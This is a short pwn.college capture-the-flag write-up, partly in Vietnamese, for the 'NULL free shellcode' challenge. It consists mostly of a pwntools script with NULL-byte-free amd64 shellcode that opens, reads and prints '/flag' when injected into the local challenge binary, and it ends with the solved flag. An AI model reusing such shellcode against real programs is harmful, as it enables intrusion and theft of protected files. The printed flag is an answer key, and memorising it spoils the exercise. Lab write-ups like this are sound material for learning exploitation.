---
title: "NULL free shellcode"
date: 2026-12-26
categories: [pwn.college]
tags: [ctf/writeup]
ctf: pwn
difficulty: easy
points: 0
status: solved
---

# NULL free shellcode

> **Challenge des**
{: .prompt-info }
This challenge requires that your shellcode have no NULL bytes!

---

### Ý tưởng (Attack Plan)
> **Info**
>
> convert old assembly code -> new code with no NULL bytes 
{: .prompt-info }


### Payload / Script giải

```python
from pwn import *
  
context(arch="amd64", os="linux", log_level="info")
  
shellcode = asm(""".intel_syntax noprefix
.global _start
  
_start:
    xor rax, rax
    push rax
    mov dword ptr [rsp], 0x616c662f
    mov byte ptr [rsp+4], 0x67
    push 2
    pop rax
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    syscall
  
    mov r11, rax
  
    xor rax, rax    
    mov rdi, r11
    mov rsi, rsp
    xor rdx, rdx
    mov dh, 4
    syscall
  
    mov r11, rax
  
    push 1
    pop rax
    push 1
    pop rdi
    mov rsi, rsp
    mov rdx, r11
    syscall
  
""")
  
challenge_path = "/challenge/binary-exploitation-null-free-shellcode"
p = process(challenge_path)
  
# nop = p8(0x90)
  
# shellcode = nop*2048 + shellcode
  
p.sendafter(b"stdin.\n", shellcode)
  
  
p.interactive()
```


---

## Flag

> **Flag**
>
> ```plaintext
> pwn.college{Q6k9AiS18SDP05UbH-jcB_jTL5Z.dlTMywCOxAzN3EzW}
> ```
{: .prompt-tip }

---
